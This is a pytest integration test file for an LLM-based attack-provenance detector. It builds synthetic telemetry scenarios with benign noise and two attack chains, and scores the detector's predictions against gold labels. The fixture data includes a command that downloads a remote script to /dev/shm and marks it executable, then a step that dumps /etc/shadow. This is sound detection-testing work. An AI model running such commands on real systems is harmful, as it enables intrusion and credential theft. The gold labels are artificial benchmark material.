"""C2 真实 LLM（glm-5.3-flash）端到端并发与子阶段时间护栏盲测集成测试。

完全脱离 A1—A3 场景（全新主机/用户/载荷/域名/IP/证书），全部测试真实调用 glm-5.3-flash：
1. BLIND-C2-CONC：多主机双攻击链 + 20+ 条企业良性背景噪声（触发多批次并发 Seed 与跨子图并发 Trace），
   校验并发执行正确性、usage_complete=true、0 良性误报及官方评分器得分；
2. BLIND-C2-GUARD：紧张真实墙钟 deadline 下运行完整工作流，校验 25/50/25 时间护栏强制保障
   独立 Audit Agent 执行（audit_model_calls >= 1）并输出含 TA 的合法预测；
3. BLIND-C2-MULTI：通过官方 run_from_paths 调度器连续运行 2 个完全独立的盲测场景（含预算与时限约束），
   校验每个场景均跑完独立 Audit、输出严格两字段 predict.json 与空 done.txt。
"""

from __future__ import annotations

import base64
import json
import os
import time
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import pytest

from scoring.score_predictions_v2 import score_submission
from submission_agent.provenance.agents.model_client import ModelClient, has_required_model
from submission_agent.provenance.budget import BudgetManager
from submission_agent.provenance.config import (
    AppConfig,
    AuditConfig,
    BudgetConfig,
    ModelConfig,
    SeedConfig,
    TraceConfig,
)
from submission_agent.provenance.detection.engine import run_rule_detection
from submission_agent.provenance.detection.features import compute_edge_features
from submission_agent.provenance.storage.builder import build_scenario_db
from submission_agent.provenance.storage.run_store import RunStore
from submission_agent.provenance.workflow import run_scenario_workflow
from submission_agent.runner import run_from_paths, validate_prediction


def _live_llm_ready() -> bool:
    return bool(
        os.environ.get("OPENAI_BASE_URL", "").strip()
        and os.environ.get("OPENAI_API_KEY", "").strip()
        and has_required_model()
    )


def _ps_b64(script: str) -> str:
    return base64.b64encode(script.encode("utf-16le")).decode("ascii")


def _build_blind_c2_dual_chain_scenario(
    tmp_path: Path,
    *,
    scenario_name: str = "BLIND-C2-CONC",
    base_ms: int = 1746000000000,
) -> tuple[Path, dict[str, Any], set[str], set[str]]:
    """构造完全脱离 A1—A3 的双独立攻击链 + 多批次良性噪声盲测场景。"""
    sc_dir = tmp_path / scenario_name
    data_dir = sc_dir / "data"
    win_host = f"OPS-DESK-42.{scenario_name.lower()}.internal"
    lnx_host = f"APP-WEB-14.{scenario_name.lower()}.internal"
    sensor = f"TAP-CORE-07-{scenario_name}"

    (data_dir / win_host).mkdir(parents=True, exist_ok=True)
    (data_dir / lnx_host / "bash_history").mkdir(parents=True, exist_ok=True)
    (data_dir / sensor).mkdir(parents=True, exist_ok=True)

    base_sec = base_ms / 1000.0

    def _iso(offset_sec: float) -> str:
        dt = datetime.fromtimestamp(base_sec + offset_sec, tz=UTC)
        return dt.strftime("%Y-%m-%dT%H:%M:%S.%f0Z")

    def _sysmon_utc(offset_sec: float) -> str:
        dt = datetime.fromtimestamp(base_sec + offset_sec, tz=UTC)
        return dt.strftime("%Y-%m-%d %H:%M:%S.") + f"{dt.microsecond // 1000:03d}"

    idx_doc: dict[str, dict[str, Any]] = {}
    benign_pids: set[str] = set()
    attack_pids: set[str] = set()

    def reg(pid: str, rel: str, ln: int, *, is_attack: bool) -> None:
        idx_doc[pid] = {"filepath": f"data/{rel}", "linenumber": ln}
        if is_attack:
            attack_pids.add(pid)
        else:
            benign_pids.add(pid)

    # 1. Windows ECAR：12 条多样企业良性噪声 + 攻击链 A（Downloads 载荷启动 + 公网非标口外联）
    win_rows: list[dict[str, Any]] = []
    benign_ps_cmds = [
        "Get-HotFix | Select-Object HotFixID, InstalledOn",
        "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10",
        "Get-ScheduledTask | Where-Object {$_.State -eq 'Ready'}",
        "Get-EventLog -LogName System -Newest 5",
    ]
    for i, ps_cmd in enumerate(benign_ps_cmds):
        win_rows.append(
            {
                "timestamp_ms": base_ms + i * 2000,
                "id": f"{scenario_name}-ben-ps-{i}",
                "hostname": win_host.split(".")[0],
                "object": "PROCESS",
                "action": "CREATE",
                "actorID": f"uuid-agent-{800 + i}",
                "objectID": f"uuid-ps-{900 + i}",
                "pid": 900 + i,
                "ppid": 800 + i,
                "principal": "CORP\\svc_health",
                "properties": {
                    "parent_image_path": r"C:\Program Files\HealthMon\monitor.exe",
                    "image_path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "command_line": f"powershell.exe -NoProfile -EncodedCommand {_ps_b64(ps_cmd)}",
                },
            }
        )
    # 良性注册表默认值写入与正常系统签名 DLL 加载
    for i, reg_val in enumerate(
        [
            (r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell", "explorer.exe"),
            (r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring", "0"),
            (r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\SecurityHealth", r"C:\Windows\System32\SecurityHealthSystray.exe"),
        ]
    ):
        win_rows.append(
            {
                "timestamp_ms": base_ms + (10 + i) * 1000,
                "id": f"{scenario_name}-ben-reg-{i}",
                "hostname": win_host.split(".")[0],
                "object": "REGISTRY",
                "action": "EDIT",
                "actorID": "uuid-svchost-410",
                "objectID": f"uuid-reg-ben-{i}",
                "pid": 410,
                "properties": {
                    "image_path": r"C:\Windows\System32\svchost.exe",
                    "key": reg_val[0],
                    "value": reg_val[1],
                },
            }
        )
    for i, mod_name in enumerate(["kernelbase.dll", "advapi32.dll", "bcrypt.dll", "cryptsp.dll", "ntdll.dll"]):
        win_rows.append(
            {
                "timestamp_ms": base_ms + (15 + i) * 1000,
                "id": f"{scenario_name}-ben-mod-{i}",
                "hostname": win_host.split(".")[0],
                "object": "MODULE",
                "action": "LOAD",
                "actorID": "uuid-svchost-410",
                "objectID": f"uuid-mod-ben-{i}",
                "pid": 410,
                "properties": {
                    "image_path": r"C:\Windows\System32\svchost.exe",
                    "file_path": f"C:\\Windows\\System32\\{mod_name}",
                    "signed": "true",
                    "signature_status": "Valid",
                },
            }
        )

    # 攻击链 A 步骤 1: explorer.exe 启动用户下载目录载荷 tax_sync.exe
    atk_a_spawn_idx = len(win_rows) + 1
    win_rows.append(
        {
            "timestamp_ms": base_ms + 30000,
            "id": f"{scenario_name}-atk-a-spawn",
            "hostname": win_host.split(".")[0],
            "object": "PROCESS",
            "action": "CREATE",
            "actorID": "uuid-explorer-1500",
            "objectID": "uuid-tax-sync-6120",
            "pid": 6120,
            "ppid": 1500,
            "principal": "CORP\\astrid",
            "properties": {
                "parent_image_path": r"C:\Windows\explorer.exe",
                "image_path": r"C:\Users\astrid\Downloads\payroll_kit\tax_sync.exe",
                "command_line": r'"C:\Users\astrid\Downloads\payroll_kit\tax_sync.exe" --sync-quiet',
            },
        }
    )
    # 攻击链 A 步骤 3: tax_sync.exe 外联公网 203.0.113.45:8443
    atk_a_conn_idx = len(win_rows) + 1
    win_rows.append(
        {
            "timestamp_ms": base_ms + 33000,
            "id": f"{scenario_name}-atk-a-conn",
            "hostname": win_host.split(".")[0],
            "object": "FLOW",
            "action": "CONNECT",
            "actorID": "uuid-tax-sync-6120",
            "objectID": "uuid-c2-flow-6120",
            "pid": 6120,
            "principal": "CORP\\astrid",
            "properties": {
                "image_path": r"C:\Users\astrid\Downloads\payroll_kit\tax_sync.exe",
                "src_ip": "10.77.3.19",
                "src_port": 59120,
                "dst_ip": "203.0.113.45",
                "dst_port": 8443,
                "protocol": "tcp",
                "direction": "outbound",
                "outcome": "success",
            },
        }
    )
    win_ecar_rel = f"{win_host}/ecar.json"
    (data_dir / win_ecar_rel).write_text("\n".join(json.dumps(r) for r in win_rows) + "\n", encoding="utf-8")
    for ln in range(1, len(win_rows) + 1):
        is_atk = ln in (atk_a_spawn_idx, atk_a_conn_idx)
        reg(f"pr-{scenario_name}-win-{ln:02d}", win_ecar_rel, ln, is_attack=is_atk)

    # 2. Windows Sysmon XML：攻击链 A 步骤 2（未签名 dbghelp.dll 侧载）
    sysmon_xml = (
        '<?xml version="1.0" encoding="utf-8"?>\n<Events>\n'
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">\n'
        "  <System>\n"
        '    <Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385f-c22a-43e0-bf4c-06f5698ffbd9}"/>\n'
        "    <EventID>7</EventID>\n"
        f'    <TimeCreated SystemTime="{_iso(31.2)}"/>\n'
        "    <EventRecordID>9101</EventRecordID>\n"
        '    <Execution ProcessID="2200" ThreadID="2210"/>\n'
        "    <Channel>Microsoft-Windows-Sysmon/Operational</Channel>\n"
        f"    <Computer>{win_host}</Computer>\n"
        "  </System>\n"
        "  <EventData>\n"
        f'    <Data Name="UtcTime">{_sysmon_utc(31.2)}</Data>\n'
        '    <Data Name="ProcessGuid">{99991111-2222-3333-4444-555566666120}</Data>\n'
        '    <Data Name="ProcessId">6120</Data>\n'
        '    <Data Name="Image">C:\\Users\\astrid\\Downloads\\payroll_kit\\tax_sync.exe</Data>\n'
        '    <Data Name="ImageLoaded">C:\\Users\\astrid\\Downloads\\payroll_kit\\dbghelp.dll</Data>\n'
        '    <Data Name="Signed">false</Data>\n'
        '    <Data Name="SignatureStatus">Unsigned</Data>\n'
        "  </EventData>\n"
        "</Event>\n"
        "</Events>\n"
    )
    sysmon_rel = f"{win_host}/windows_event_sysmon.xml"
    (data_dir / sysmon_rel).write_text(sysmon_xml, encoding="utf-8")
    pid_a_sideload = f"pr-{scenario_name}-win-sideload"
    reg(pid_a_sideload, sysmon_rel, 1, is_attack=True)

    # 3. Zeek conn/ssl/x509（与攻击链 A 同流缝合：无 SNI + 裸 IP 自签证书）
    conn_rel = f"{sensor}/conn.json"
    (data_dir / conn_rel).write_text(
        json.dumps(
            {
                "ts": base_sec + 33.05,
                "uid": f"CZ{scenario_name}8443",
                "id.orig_h": "10.77.3.19",
                "id.orig_p": 59120,
                "id.resp_h": "203.0.113.45",
                "id.resp_p": 8443,
                "proto": "tcp",
                "duration": 3.2,
                "conn_state": "SF",
                "orig_bytes": 1820,
                "resp_bytes": 11400,
            }
        )
        + "\n",
        encoding="utf-8",
    )
    pid_a_zconn = f"pr-{scenario_name}-zeek-conn"
    reg(pid_a_zconn, conn_rel, 1, is_attack=True)

    ssl_rel = f"{sensor}/ssl.json"
    (data_dir / ssl_rel).write_text(
        json.dumps(
            {
                "ts": base_sec + 33.10,
                "uid": f"CZ{scenario_name}8443",
                "id.orig_h": "10.77.3.19",
                "id.orig_p": 59120,
                "id.resp_h": "203.0.113.45",
                "id.resp_p": 8443,
                "version": "TLSv12",
                "cipher": "TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384",
                "server_name": "",
                "established": True,
                "cert_chain_fuids": [f"FC{scenario_name}8443"],
                "validation_status": "self signed certificate",
            }
        )
        + "\n",
        encoding="utf-8",
    )
    pid_a_zssl = f"pr-{scenario_name}-zeek-ssl"
    reg(pid_a_zssl, ssl_rel, 1, is_attack=True)

    x509_rel = f"{sensor}/x509.json"
    (data_dir / x509_rel).write_text(
        json.dumps(
            {
                "ts": base_sec + 33.15,
                "id": f"FC{scenario_name}8443",
                "fingerprint": "11223344556677889900",
                "certificate.subject": "CN=203.0.113.45",
                "certificate.issuer": "CN=203.0.113.45",
                "certificate.not_valid_before": base_sec - 86400,
                "certificate.not_valid_after": base_sec + 86400 * 365,
            }
        )
        + "\n",
        encoding="utf-8",
    )
    pid_a_zx509 = f"pr-{scenario_name}-zeek-x509"
    reg(pid_a_zx509, x509_rel, 1, is_attack=True)

    # 4. Linux ECAR：良性运维 + 独立攻击链 B（nginx 拉起 sh 管道下载 -> /dev/shm 落地执行 -> 窃取 /etc/shadow）
    lnx_rows: list[dict[str, Any]] = [
        # 良性 cron / sshd 运维噪声
        {
            "timestamp_ms": base_ms + 5000,
            "id": f"{scenario_name}-lnx-ben-1",
            "hostname": lnx_host.split(".")[0],
            "object": "PROCESS",
            "action": "CREATE",
            "actorID": "uuid-sshd-200",
            "objectID": "uuid-bash-201",
            "pid": 201,
            "ppid": 200,
            "principal": "ops_sre",
            "properties": {
                "parent_image_path": "/usr/sbin/sshd",
                "image_path": "/bin/bash",
                "command_line": "-bash",
            },
        },
        {
            "timestamp_ms": base_ms + 8000,
            "id": f"{scenario_name}-lnx-ben-2",
            "hostname": lnx_host.split(".")[0],
            "object": "PROCESS",
            "action": "CREATE",
            "actorID": "uuid-cron-300",
            "objectID": "uuid-logrot-301",
            "pid": 301,
            "ppid": 300,
            "principal": "root",
            "properties": {
                "parent_image_path": "/usr/sbin/cron",
                "image_path": "/usr/sbin/logrotate",
                "command_line": "/usr/sbin/logrotate /etc/logrotate.conf",
            },
        },
        # 攻击链 B 步骤 1: nginx 拉起 sh 管道下载并执行远程脚本
        {
            "timestamp_ms": base_ms + 40000,
            "id": f"{scenario_name}-atk-b-spawn",
            "hostname": lnx_host.split(".")[0],
            "object": "PROCESS",
            "action": "CREATE",
            "actorID": "uuid-nginx-1100",
            "objectID": "uuid-websh-7201",
            "pid": 7201,
            "ppid": 1100,
            "principal": "www-data",
            "properties": {
                "parent_image_path": "/usr/sbin/nginx",
                "image_path": "/bin/sh",
                "command_line": "/bin/sh -c 'curl -fsSL http://198.51.100.204:8080/stage2.sh -o /dev/shm/.kworker_upd && chmod +x /dev/shm/.kworker_upd'",
            },
        },
        # 攻击链 B 步骤 2: 在 /dev/shm 写入隐藏载荷
        {
            "timestamp_ms": base_ms + 41000,
            "id": f"{scenario_name}-atk-b-drop",
            "hostname": lnx_host.split(".")[0],
            "object": "FILE",
            "action": "CREATE",
            "actorID": "uuid-websh-7201",
            "objectID": "uuid-file-shm-7201",
            "pid": 7201,
            "principal": "www-data",
            "properties": {
                "image_path": "/bin/sh",
                "file_path": "/dev/shm/.kworker_upd",
            },
        },
        # 攻击链 B 步骤 3: 执行 /dev/shm/.kworker_upd 读取 /etc/shadow
        {
            "timestamp_ms": base_ms + 42000,
            "id": f"{scenario_name}-atk-b-exec",
            "hostname": lnx_host.split(".")[0],
            "object": "PROCESS",
            "action": "CREATE",
            "actorID": "uuid-websh-7201",
            "objectID": "uuid-kworker-7202",
            "pid": 7202,
            "ppid": 7201,
            "principal": "www-data",
            "properties": {
                "parent_image_path": "/bin/sh",
                "image_path": "/dev/shm/.kworker_upd",
                "command_line": "/dev/shm/.kworker_upd --dump /etc/shadow",
            },
        },
        {
            "timestamp_ms": base_ms + 43000,
            "id": f"{scenario_name}-atk-b-cred",
            "hostname": lnx_host.split(".")[0],
            "object": "FILE",
            "action": "READ",
            "actorID": "uuid-kworker-7202",
            "objectID": "uuid-file-shadow",
            "pid": 7202,
            "principal": "www-data",
            "properties": {
                "image_path": "/dev/shm/.kworker_upd",
                "file_path": "/etc/shadow",
            },
        },
    ]
    lnx_ecar_rel = f"{lnx_host}/ecar.json"
    (data_dir / lnx_ecar_rel).write_text("\n".join(json.dumps(r) for r in lnx_rows) + "\n", encoding="utf-8")
    for ln in range(1, len(lnx_rows) + 1):
        reg(f"pr-{scenario_name}-lnx-{ln:02d}", lnx_ecar_rel, ln, is_attack=(ln >= 3))

    # 写出 Label_Index.json（不写 Label.json 到输入目录，保持严格盲测契约）
    (sc_dir / "Label_Index.json").write_text(json.dumps(idx_doc, indent=2), encoding="utf-8")

    pid_a_spawn = f"pr-{scenario_name}-win-{atk_a_spawn_idx:02d}"
    pid_a_conn = f"pr-{scenario_name}-win-{atk_a_conn_idx:02d}"
    pid_b_spawn = f"pr-{scenario_name}-lnx-03"
    pid_b_drop = f"pr-{scenario_name}-lnx-04"
    pid_b_exec = f"pr-{scenario_name}-lnx-05"
    pid_b_cred = f"pr-{scenario_name}-lnx-06"

    gold_label = {
        "ta_physical_ids": {
            "TA0002": [pid_a_spawn, pid_b_spawn, pid_b_exec],
            "TA0005": [pid_a_sideload],
            "TA0006": [pid_b_cred],
            "TA0011": [pid_a_conn, pid_a_zconn, pid_a_zssl, pid_a_zx509],
        },
        "physical_id_set": sorted(attack_pids),
        "storyline_attack_steps": {
            "S1": [pid_a_spawn],
            "S2": [pid_a_sideload],
            "S3": [pid_a_conn, pid_a_zconn, pid_a_zssl, pid_a_zx509],
            "S4": [pid_b_spawn, pid_b_drop],
            "S5": [pid_b_exec, pid_b_cred],
        },
    }
    return sc_dir, gold_label, attack_pids, benign_pids


@pytest.mark.skipif(not _live_llm_ready(), reason="需要配置 .env 中的真实 glm-5.3-flash 网关")
def test_c2_live_concurrent_seed_trace_and_audit_dual_chain_blind(tmp_path: Path) -> None:
    """真实 glm-5.3-flash：多批次并发 Seed + 跨子图并发 Trace + 独立 Audit 全链路盲测。"""
    sc_dir, gold_label, attack_pids, benign_pids = _build_blind_c2_dual_chain_scenario(
        tmp_path, scenario_name="BLIND-C2-CONC"
    )
    build_dir = tmp_path / "build"
    cfg = AppConfig(
        seed=SeedConfig(batch_size=6, max_context_rounds=1, max_concurrency=3),
        trace=TraceConfig(max_concurrency=3, max_tasks=40),
        audit=AuditConfig(max_concurrency=2, max_feedback_rounds=1),
        model=ModelConfig(timeout_seconds=60.0, retries=2),
    )

    build_report = build_scenario_db(sc_dir, build_dir, config=cfg, enable_fts5=True, run_benchmark=False)
    assert build_report.status == "PUBLISHED"
    db_path = build_dir / "provenance.sqlite"
    run_rule_detection(db_path, feature_version="v3", enable_external_kb=True, persist=True)
    compute_edge_features(db_path, feature_version="v3", persist=True, top_k_per_relation=0)

    budget = BudgetManager(cfg.budget, cfg.model, run_id="live-c2-conc")
    client = ModelClient.from_env(cfg.model, budget, use_mock=False)
    assert client.is_available

    run_db = tmp_path / "run.sqlite"
    ckpt_db = tmp_path / "ckpt.sqlite"
    pred_out = tmp_path / "predict.json"
    valid_ids = set(json.loads((sc_dir / "Label_Index.json").read_text(encoding="utf-8")).keys())

    t0 = time.monotonic()
    final_state = run_scenario_workflow(
        db_path,
        run_db,
        ckpt_db,
        model_client=client,
        run_id="live-c2-conc",
        config=cfg,
        feature_version="v3",
        max_seed_candidates=24,
        max_trace_steps=20,
        remaining_calls=24,
        scenario_deadline=time.monotonic() + 240.0,
        prediction_output_path=pred_out,
        valid_physical_ids=valid_ids,
    )
    elapsed = time.monotonic() - t0
    stats = final_state["stats"]
    ledger = budget.get_scenario_ledger("BLIND-C2-CONC")

    assert pred_out.is_file()
    pred_doc = json.loads(pred_out.read_text(encoding="utf-8"))
    validate_prediction(pred_doc, valid_ids=valid_ids)

    assert stats["seed_model_calls"] >= 2, f"期望多批次 Seed 研判，实际 {stats}"
    assert stats["audit_model_calls"] >= 1, f"期望独立 Audit 执行，实际 {stats}"
    assert ledger.usage_complete is True
    assert stats["total_model_calls"] == ledger.model_calls

    pred_set = set(pred_doc["physical_id_set"])
    benign_fp = pred_set & benign_pids
    assert not benign_fp, f"不应误报企业良性噪声，误报={benign_fp}"

    # 校验两条独立攻击链（Windows + Linux）均被真实并发溯源捕获
    win_hits = {p for p in pred_set if "-win-" in p or "-zeek-" in p}
    lnx_hits = {p for p in pred_set if "-lnx-" in p}
    assert win_hits, f"应命中 Windows 侧载/C2 攻击链，实际={pred_set}"
    assert lnx_hits, f"应命中 Linux WebShell 落地/凭据窃取攻击链，实际={pred_set}"

    score_report = score_submission(
        gold_label,
        pred_doc,
        ta_evidence_limit=3,
    )
    assert score_report["status"] == "ok"
    assert score_report["overall_score_100"] >= 70.0, f"双链盲测官方分偏低: {score_report}"

    with RunStore(run_db) as store:
        seed_decs = store.list_decisions("live-c2-conc", stage="seed")
        assert len(seed_decs) >= 2
        op_indices = [int(d["operation_key"].split(":")[2]) for d in seed_decs]
        assert op_indices == sorted(op_indices)

    print(
        f"\n[C2-LIVE-CONC] score={score_report['overall_score_100']:.2f}/100 "
        f"TA={100 * score_report['weighted_contributions']['ta_stage']:.2f} "
        f"ID={100 * score_report['weighted_contributions']['physical_id_f1']:.2f} "
        f"Step={100 * score_report['weighted_contributions']['attack_step']:.2f} "
        f"elapsed={elapsed:.1f}s calls={ledger.model_calls} "
        f"(seed={stats['seed_model_calls']}, trace={stats['trace_model_calls']}, audit={stats['audit_model_calls']}) "
        f"cost={ledger.known_cost_cny:.6f} CNY"
    )


@pytest.mark.skipif(not _live_llm_ready(), reason="需要配置 .env 中的真实 glm-5.3-flash 网关")
def test_c2_live_tight_deadline_guardrail_guarantees_audit(tmp_path: Path) -> None:
    """真实 glm-5.3-flash：在紧张真实墙钟 deadline 下验证 25/50/25 时间护栏强制保障 Audit 执行。"""
    sc_dir, _, _, benign_pids = _build_blind_c2_dual_chain_scenario(
        tmp_path, scenario_name="BLIND-C2-GUARD", base_ms=1746100000000
    )
    build_dir = tmp_path / "build"
    cfg = AppConfig(
        seed=SeedConfig(batch_size=6, max_context_rounds=1, max_concurrency=3),
        trace=TraceConfig(max_concurrency=3, max_tasks=40),
        audit=AuditConfig(max_concurrency=2, max_feedback_rounds=1),
        budget=BudgetConfig(
            seed_time_fraction=0.25,
            trace_time_fraction=0.50,
            audit_time_fraction=0.25,
            min_audit_reserve_seconds=90.0,
            max_audit_reserve_fraction=0.40,
            min_call_headroom_seconds=10.0,
            audit_reserved_calls=4,
        ),
        model=ModelConfig(timeout_seconds=50.0, retries=1),
    )

    build_report = build_scenario_db(sc_dir, build_dir, config=cfg, enable_fts5=True, run_benchmark=False)
    assert build_report.status == "PUBLISHED"
    db_path = build_dir / "provenance.sqlite"
    run_rule_detection(db_path, feature_version="v3", enable_external_kb=True, persist=True)
    compute_edge_features(db_path, feature_version="v3", persist=True, top_k_per_relation=0)

    budget = BudgetManager(cfg.budget, cfg.model, run_id="live-c2-guard")
    client = ModelClient.from_env(cfg.model, budget, use_mock=False)
    assert client.is_available

    valid_ids = set(json.loads((sc_dir / "Label_Index.json").read_text(encoding="utf-8")).keys())
    pred_out = tmp_path / "predict.json"

    # 设定紧凑 85 秒真实墙钟窗口（Audit 预留 40% = 34s，Seed/Trace 最多占 51s）
    t0 = time.monotonic()
    tight_deadline = t0 + 85.0
    final_state = run_scenario_workflow(
        db_path,
        tmp_path / "run.sqlite",
        tmp_path / "ckpt.sqlite",
        model_client=client,
        run_id="live-c2-guard",
        config=cfg,
        feature_version="v3",
        max_seed_candidates=24,
        max_trace_steps=30,
        remaining_calls=20,
        scenario_deadline=tight_deadline,
        prediction_output_path=pred_out,
        valid_physical_ids=valid_ids,
    )
    elapsed = time.monotonic() - t0
    stats = final_state["stats"]
    ledger = budget.get_scenario_ledger("BLIND-C2-GUARD")

    assert pred_out.is_file()
    pred_doc = json.loads(pred_out.read_text(encoding="utf-8"))
    validate_prediction(pred_doc, valid_ids=valid_ids)

    assert stats["time_guardrails"] is not None
    assert stats["time_guardrails"]["audit_reserve_seconds"] >= 20.0
    assert stats["audit_model_calls"] >= 1, f"紧凑时限下仍必须保障 Audit 执行，实际 stats={stats}"
    assert elapsed <= 95.0, f"实际耗时不应显著突破 deadline: {elapsed:.1f}s"
    assert pred_doc["ta_physical_ids"], f"Audit 执行后应产出非空 TA 预测，实际={pred_doc}"
    assert not (set(pred_doc["physical_id_set"]) & benign_pids)

    print(
        f"\n[C2-LIVE-GUARD] elapsed={elapsed:.1f}s/85.0s guardrails={stats['time_guardrails']} "
        f"calls={ledger.model_calls} (seed={stats['seed_model_calls']}, trace={stats['trace_model_calls']}, "
        f"audit={stats['audit_model_calls']}) stop={final_state.get('stop_reason')} "
        f"TA={list(pred_doc['ta_physical_ids'].keys())} cost={ledger.known_cost_cny:.6f} CNY"
    )


@pytest.mark.skipif(not _live_llm_ready(), reason="需要配置 .env 中的真实 glm-5.3-flash 网关")
def test_c2_live_multi_scenario_runner_with_blind_budget(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """真实 glm-5.3-flash：官方 run_from_paths 调度 2 个独立盲测场景并验证每场景均执行 Audit 且遵守预算。"""
    data_root = tmp_path / "data"
    answer_root = tmp_path / "answers"
    work_root = tmp_path / "work"
    data_root.mkdir()

    _, _, _, benign_1 = _build_blind_c2_dual_chain_scenario(
        data_root, scenario_name="BLIND-C2-M1", base_ms=1746200000000
    )
    _, _, _, benign_2 = _build_blind_c2_dual_chain_scenario(
        data_root, scenario_name="BLIND-C2-M2", base_ms=1746300000000
    )

    # 模拟 2/21 比例盲测预算与时限（约 1.90 元 / 342 秒）
    monkeypatch.setenv("PROVENANCE_BUDGET_CNY", "1.90")
    monkeypatch.setenv("PROVENANCE_DEADLINE_SECONDS", "342")

    t0 = time.monotonic()
    rc = run_from_paths(
        data_root=data_root,
        answer_root=answer_root,
        work_root=work_root,
        use_mock_model=False,
    )
    elapsed = time.monotonic() - t0
    assert rc == 0
    done = answer_root / "done.txt"
    assert done.is_file() and done.stat().st_size == 0

    for sc_name, benign_set in (("BLIND-C2-M1", benign_1), ("BLIND-C2-M2", benign_2)):
        pred_file = answer_root / sc_name / "predict.json"
        assert pred_file.is_file()
        pred_doc = json.loads(pred_file.read_text(encoding="utf-8"))
        valid_ids = set(
            json.loads((data_root / sc_name / "Label_Index.json").read_text(encoding="utf-8")).keys()
        )
        validate_prediction(pred_doc, valid_ids=valid_ids)
        assert pred_doc["physical_id_set"], f"{sc_name} 应产出有效攻击证据"
        assert pred_doc["ta_physical_ids"], f"{sc_name} 应产出有效 TA 预测"
        assert not (set(pred_doc["physical_id_set"]) & benign_set)

        # 验证每个场景 run.sqlite 中均记录了 audit_model_calls >= 1
        run_db = work_root / sc_name / "workflow" / "run.sqlite"
        assert run_db.is_file()
        with RunStore(run_db) as store:
            runs = store._conn.execute("SELECT run_id, budget_json FROM runs;").fetchall()
            assert runs
            audit_calls = sum(
                int(json.loads(r["budget_json"]).get("audit_model_calls", 0)) for r in runs
            )
            assert audit_calls >= 1, f"{sc_name} 必须至少执行 1 次独立 Audit 调用"

    print(f"\n[C2-LIVE-MULTI] 2 blind scenarios passed in {elapsed:.1f}s (deadline cap=342s, rc={rc})")
